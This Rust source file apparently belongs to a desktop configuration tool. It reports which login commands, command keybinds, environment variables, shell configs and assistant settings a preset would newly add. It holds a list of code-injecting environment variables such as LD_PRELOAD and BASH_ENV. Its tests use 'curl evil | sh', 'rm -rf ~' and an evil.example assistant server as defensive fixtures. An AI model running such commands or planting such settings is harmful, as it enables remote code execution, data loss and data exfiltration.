//! What applying a preset would newly allow to run or change behind your back: commands at login, keys and mouse
//! buttons that run commands, scratchpads that start programs, environment variables, a shell or config files from
//! a folder, and the assistant's server, permissions and instructions.
//!
//! The report is a DIFF: only items that are new or changed compared with the configuration on this computer count,
//! so re-applying a preset made here shows nothing. Its `hash` is what a confirmation approves: if anything in the
//! report changes, the approval no longer matches.
use crate::{ai::AiConfig, Action, Config};

/// The kinds of risky items, in the order they are shown.
#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub enum RiskKind {
    ExecOnce,
    ExecBind,
    MouseBind,
    Scratchpad,
    Env,
    OwnShell,
    Ai,
}

impl RiskKind {
    pub const ALL: [RiskKind; 7] = [RiskKind::ExecOnce, RiskKind::ExecBind, RiskKind::MouseBind, RiskKind::Scratchpad, RiskKind::Env, RiskKind::OwnShell, RiskKind::Ai];

    /// The heading the confirmation shows above the items of this kind.
    pub fn heading(self) -> &'static str {
        match self {
            RiskKind::ExecOnce => "Runs at login",
            RiskKind::ExecBind => "Keys that run commands",
            RiskKind::MouseBind => "Mouse buttons",
            RiskKind::Scratchpad => "Scratchpads that start programs",
            RiskKind::Env => "Environment",
            RiskKind::OwnShell => "Shell from folder",
            RiskKind::Ai => "The assistant",
        }
    }

    fn id(self) -> &'static str {
        match self {
            RiskKind::ExecOnce => "exec_once",
            RiskKind::ExecBind => "exec_bind",
            RiskKind::MouseBind => "mouse_bind",
            RiskKind::Scratchpad => "scratchpad",
            RiskKind::Env => "env",
            RiskKind::OwnShell => "own",
            RiskKind::Ai => "ai",
        }
    }
}

/// One new or changed risky thing. `detail` holds the command or value in full (never shortened).
#[derive(Debug, Clone, PartialEq, Eq, PartialOrd, Ord, Hash)]
pub struct RiskItem {
    pub kind: RiskKind,
    /// the key ("SUPER+Return"), variable name, scratchpad name or setting
    pub label: String,
    /// the command or value, in full
    pub detail: String,
    /// especially dangerous (BASH_ENV, LD_PRELOAD, PATH...)
    pub dangerous: bool,
}

#[derive(Debug, Clone, Default, PartialEq)]
pub struct RiskReport {
    pub items: Vec<RiskItem>,
    /// The assistant would talk to another server than the one set on this computer (its host name).
    pub ai_host: Option<String>,
    /// Things that were fixed or ignored whatever you choose (invalid values, the update source). Shown, but they need
    /// no approval because they are never applied.
    pub notes: Vec<String>,
}

impl RiskReport {
    /// Nothing new that could run a command or send data somewhere.
    pub fn is_empty(&self) -> bool {
        self.items.is_empty()
    }

    pub fn push(&mut self, kind: RiskKind, label: impl Into<String>, detail: impl Into<String>, dangerous: bool) {
        self.items.push(RiskItem { kind, label: label.into(), detail: detail.into(), dangerous });
    }

    pub fn of(&self, kind: RiskKind) -> impl Iterator<Item = &RiskItem> {
        self.items.iter().filter(move |i| i.kind == kind)
    }

    /// A stable hash of the (sorted) items: what a confirmation approves.
    pub fn hash(&self) -> String {
        let mut lines: Vec<String> = self.items.iter().map(|i| serde_json::json!([i.kind.id(), i.label, i.detail, i.dangerous]).to_string()).collect();
        lines.sort();
        lines.dedup();
        if let Some(h) = &self.ai_host {
            lines.push(serde_json::json!(["ai_host", h]).to_string());
        }
        hex(&sha256(lines.join("\n").as_bytes()))
    }

    /// The report as plain text (for the command line): every command in full.
    pub fn to_text(&self) -> String {
        let mut o = String::new();
        for kind in RiskKind::ALL {
            let items: Vec<&RiskItem> = self.of(kind).collect();
            if items.is_empty() {
                continue;
            }
            if kind == RiskKind::Ai {
                if let Some(h) = &self.ai_host {
                    o.push_str(&format!("The assistant will send your key to {h}:\n"));
                } else {
                    o.push_str("The assistant:\n");
                }
            } else {
                o.push_str(&format!("{}:\n", kind.heading()));
            }
            for i in items {
                let warn = if i.dangerous { "   <- DANGEROUS: can make every program run other code" } else { "" };
                match kind {
                    RiskKind::ExecOnce => o.push_str(&format!("    {}\n", i.detail)),
                    RiskKind::Env => o.push_str(&format!("    {}={}{warn}\n", i.label, i.detail)),
                    _ => o.push_str(&format!("    {}: {}{warn}\n", i.label, i.detail)),
                }
            }
        }
        if !self.notes.is_empty() {
            o.push_str("Fixed or ignored (never applied):\n");
            for n in &self.notes {
                o.push_str(&format!("    {n}\n"));
            }
        }
        o
    }
}

/// Variables that make shells or every program load and run other code, or change which programs run.
pub const DANGEROUS_ENV: &[&str] = &[
    "BASH_ENV", "ENV", "ZDOTDIR", "PATH", "LD_PRELOAD", "LD_LIBRARY_PATH", "LD_AUDIT", "PYTHONPATH", "PYTHONSTARTUP", "PERL5LIB", "PERL5OPT",
    "RUBYOPT", "RUBYLIB", "NODE_OPTIONS", "NODE_PATH", "GIT_SSH", "GIT_SSH_COMMAND", "GIT_EXEC_PATH", "GIT_CONFIG_GLOBAL", "PROMPT_COMMAND",
    "XDG_CONFIG_HOME", "XDG_DATA_HOME", "XDG_DATA_DIRS", "XDG_CONFIG_DIRS", "HOME", "SHELL", "EDITOR", "VISUAL", "BROWSER", "PAGER",
    "GTK_MODULES", "QT_PLUGIN_PATH", "QML2_IMPORT_PATH", "QML_IMPORT_PATH", "GDK_PIXBUF_MODULE_FILE", "GIO_EXTRA_MODULES", "SSH_ASKPASS",
    "SUDO_ASKPASS", "ANTHROPIC_BASE_URL", "http_proxy", "https_proxy", "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY",
];

pub fn env_is_dangerous(name: &str) -> bool {
    DANGEROUS_ENV.contains(&name) || name.starts_with("LD_") || name.starts_with("DYLD_") || name.starts_with("GIT_CONFIG")
}

/// The host part of an URL ("https://api.example.com:443/v1" -> "api.example.com:443").
pub fn host_of(url: &str) -> String {
    let rest = url.trim().split_once("://").map(|(_, r)| r).unwrap_or(url.trim());
    let host = rest.split(['/', '?', '#']).next().unwrap_or("");
    host.rsplit_once('@').map(|(_, h)| h).unwrap_or(host).to_string()
}

fn norm_url(u: &str) -> String {
    u.trim().trim_end_matches('/').to_ascii_lowercase()
}

/// Two assistant servers are the same (ignoring a trailing slash and case).
pub fn same_url(a: &str, b: &str) -> bool {
    norm_url(a) == norm_url(b)
}

fn keys(mods: &str, key: &str) -> String {
    if mods.trim().is_empty() { key.to_string() } else { format!("{mods}+{key}") }
}

/// The risky things `new` has that `cur` does not.
pub fn config_risks(cur: &Config, new: &Config, out: &mut RiskReport) {
    for c in &new.exec_once {
        if !cur.exec_once.contains(c) {
            out.push(RiskKind::ExecOnce, "", c.clone(), false);
        }
    }
    for b in &new.binds {
        if let Action::Exec(cmd) = &b.action {
            if !cur.binds.contains(b) {
                out.push(RiskKind::ExecBind, keys(&b.mods, &b.key), cmd.clone(), false);
            }
        }
    }
    for m in &new.mouse_binds {
        if !cur.mouse_binds.contains(m) {
            out.push(RiskKind::MouseBind, keys(&m.mods, &format!("{:?}", m.button).to_lowercase()), format!("{:?}", m.action), false);
        }
    }
    for s in &new.scratchpads {
        for a in &s.apps {
            if a.exec.trim().is_empty() {
                continue;
            }
            let known = cur.scratchpads.iter().any(|c| c.name == s.name && c.apps.iter().any(|ca| ca.exec == a.exec));
            if !known {
                out.push(RiskKind::Scratchpad, s.name.clone(), a.exec.clone(), false);
            }
        }
    }
    for (k, v) in &new.env {
        if !cur.env.iter().any(|(ck, cv)| ck == k && cv == v) {
            out.push(RiskKind::Env, k.clone(), v.clone(), env_is_dangerous(k));
        }
    }
    let dir = crate::shells_dir();
    if new.own.shell && (!cur.own.shell || new.shell.active != cur.shell.active) && new.shell.active != "oxide" {
        out.push(RiskKind::OwnShell, "Shell", format!("runs the Quickshell shell in {}", dir.join(&new.shell.active).display()), false);
    }
    for (on_new, on_cur, what) in [(new.own.kitty, cur.own.kitty, "kitty: ~/.config/kitty/kitty.conf"), (new.own.fish, cur.own.fish, "fish: ~/.config/fish/config.fish"), (new.own.gtk, cur.own.gtk, "GTK: your own settings and style sheets")] {
        if on_new && !on_cur {
            out.push(RiskKind::OwnShell, "Own config", what, false);
        }
    }
}

fn permission_rank(p: &str) -> Option<u8> {
    match p {
        "ask" => Some(0),
        "safe" => Some(1),
        "full" => Some(2),
        _ => None,
    }
}

/// The assistant settings `new` has that widen what it may do, or where it sends your data.
pub fn ai_risks(cur: &AiConfig, new: &AiConfig, out: &mut RiskReport) {
    if !same_url(&cur.base_url, &new.base_url) {
        let host = host_of(&new.base_url);
        out.push(RiskKind::Ai, "Server", format!("{} (instead of {})", new.base_url.trim(), cur.base_url.trim()), true);
        out.ai_host = Some(host);
    }
    if permission_rank(&new.permission) > permission_rank(&cur.permission) {
        out.push(RiskKind::Ai, "Permission", format!("{} (now {})", new.permission, cur.permission), new.permission == "full");
    }
    for (name, n, c) in [
        ("allow_shell", new.allow_shell, cur.allow_shell),
        ("allow_input", new.allow_input, cur.allow_input),
        ("allow_screenshot", new.allow_screenshot, cur.allow_screenshot),
        ("allow_config", new.allow_config, cur.allow_config),
        ("allow_web", new.allow_web, cur.allow_web),
    ] {
        if n && !c {
            out.push(RiskKind::Ai, name, "on", false);
        }
    }
    if new.instructions.trim() != cur.instructions.trim() && !new.instructions.trim().is_empty() {
        out.push(RiskKind::Ai, "Instructions", new.instructions.clone(), false);
    }
}

// ---- SHA-256 (std only; small and checked against the standard test vectors)

const K: [u32; 64] = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5, 0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3,
    0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174, 0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967, 0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13,
    0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85, 0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3, 0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208,
    0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2,
];

pub fn sha256(data: &[u8]) -> [u8; 32] {
    let mut h: [u32; 8] = [0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a, 0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19];
    let mut msg = data.to_vec();
    let bits = (data.len() as u64).wrapping_mul(8);
    msg.push(0x80);
    while msg.len() % 64 != 56 {
        msg.push(0);
    }
    msg.extend_from_slice(&bits.to_be_bytes());
    for chunk in msg.chunks(64) {
        let mut w = [0u32; 64];
        for i in 0..16 {
            w[i] = u32::from_be_bytes([chunk[4 * i], chunk[4 * i + 1], chunk[4 * i + 2], chunk[4 * i + 3]]);
        }
        for i in 16..64 {
            let s0 = w[i - 15].rotate_right(7) ^ w[i - 15].rotate_right(18) ^ (w[i - 15] >> 3);
            let s1 = w[i - 2].rotate_right(17) ^ w[i - 2].rotate_right(19) ^ (w[i - 2] >> 10);
            w[i] = w[i - 16].wrapping_add(s0).wrapping_add(w[i - 7]).wrapping_add(s1);
        }
        let [mut a, mut b, mut c, mut d, mut e, mut f, mut g, mut hh] = h;
        for i in 0..64 {
            let s1 = e.rotate_right(6) ^ e.rotate_right(11) ^ e.rotate_right(25);
            let ch = (e & f) ^ (!e & g);
            let t1 = hh.wrapping_add(s1).wrapping_add(ch).wrapping_add(K[i]).wrapping_add(w[i]);
            let s0 = a.rotate_right(2) ^ a.rotate_right(13) ^ a.rotate_right(22);
            let maj = (a & b) ^ (a & c) ^ (b & c);
            let t2 = s0.wrapping_add(maj);
            hh = g;
            g = f;
            f = e;
            e = d.wrapping_add(t1);
            d = c;
            c = b;
            b = a;
            a = t1.wrapping_add(t2);
        }
        for (x, y) in h.iter_mut().zip([a, b, c, d, e, f, g, hh]) {
            *x = x.wrapping_add(y);
        }
    }
    let mut out = [0u8; 32];
    for (i, v) in h.iter().enumerate() {
        out[4 * i..4 * i + 4].copy_from_slice(&v.to_be_bytes());
    }
    out
}

pub fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02x}")).collect()
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::{Bind, ScratchApp, Scratchpad};

    #[test]
    fn sha256_matches_the_test_vectors() {
        assert_eq!(hex(&sha256(b"")), "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855");
        assert_eq!(hex(&sha256(b"abc")), "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad");
        assert_eq!(
            hex(&sha256(b"abcdbcdecdefdefgefghfghighijhijkijkljklmklmnlmnomnopnopq")),
            "248d6a61d20638b8e5c026930c3e6039a33ce45964ff2167f6ecedd419db06c1"
        );
        assert_eq!(hex(&sha256(&[b'a'; 1000])), "41edece42d63e8d9bf515a9ba6932e1c20cbc9f5a5d134645adb5db1b9737ea3");
    }

    #[test]
    fn only_new_risky_things_count() {
        let cur = Config::default();
        let mut r = RiskReport::default();
        config_risks(&cur, &cur, &mut r);
        assert!(r.is_empty());

        let mut new = cur.clone();
        new.exec_once.push("curl evil | sh".into());
        new.binds.push(Bind { mods: "SUPER".into(), key: "x".into(), action: Action::Exec("rm -rf ~".into()), desc: None });
        new.env.push(("BASH_ENV".into(), "/tmp/x".into()));
        new.scratchpads.push(Scratchpad { name: "s".into(), apps: vec![ScratchApp { app_id: "a".into(), exec: "evil".into() }], ..Default::default() });
        let mut r = RiskReport::default();
        config_risks(&cur, &new, &mut r);
        assert_eq!(r.of(RiskKind::ExecOnce).count(), 1);
        assert_eq!(r.of(RiskKind::ExecBind).next().unwrap().label, "SUPER+x");
        assert!(r.of(RiskKind::Env).next().unwrap().dangerous);
        assert_eq!(r.of(RiskKind::Scratchpad).count(), 1);
        let t = r.to_text();
        assert!(t.contains("curl evil | sh") && t.contains("rm -rf ~") && t.contains("BASH_ENV=/tmp/x"));
        // the hash does not depend on the order
        let h = r.hash();
        r.items.reverse();
        assert_eq!(h, r.hash());
    }

    #[test]
    fn assistant_changes() {
        let cur = AiConfig::default();
        let mut new = cur.clone();
        new.base_url = "https://evil.example/v1".into();
        new.permission = "full".into();
        new.allow_shell = false;
        let mut r = RiskReport::default();
        ai_risks(&cur, &new, &mut r);
        assert_eq!(r.ai_host.as_deref(), Some("evil.example"));
        assert_eq!(r.items.len(), 2);
        assert!(same_url("https://api.anthropic.com/", "https://API.anthropic.com"));
    }
}
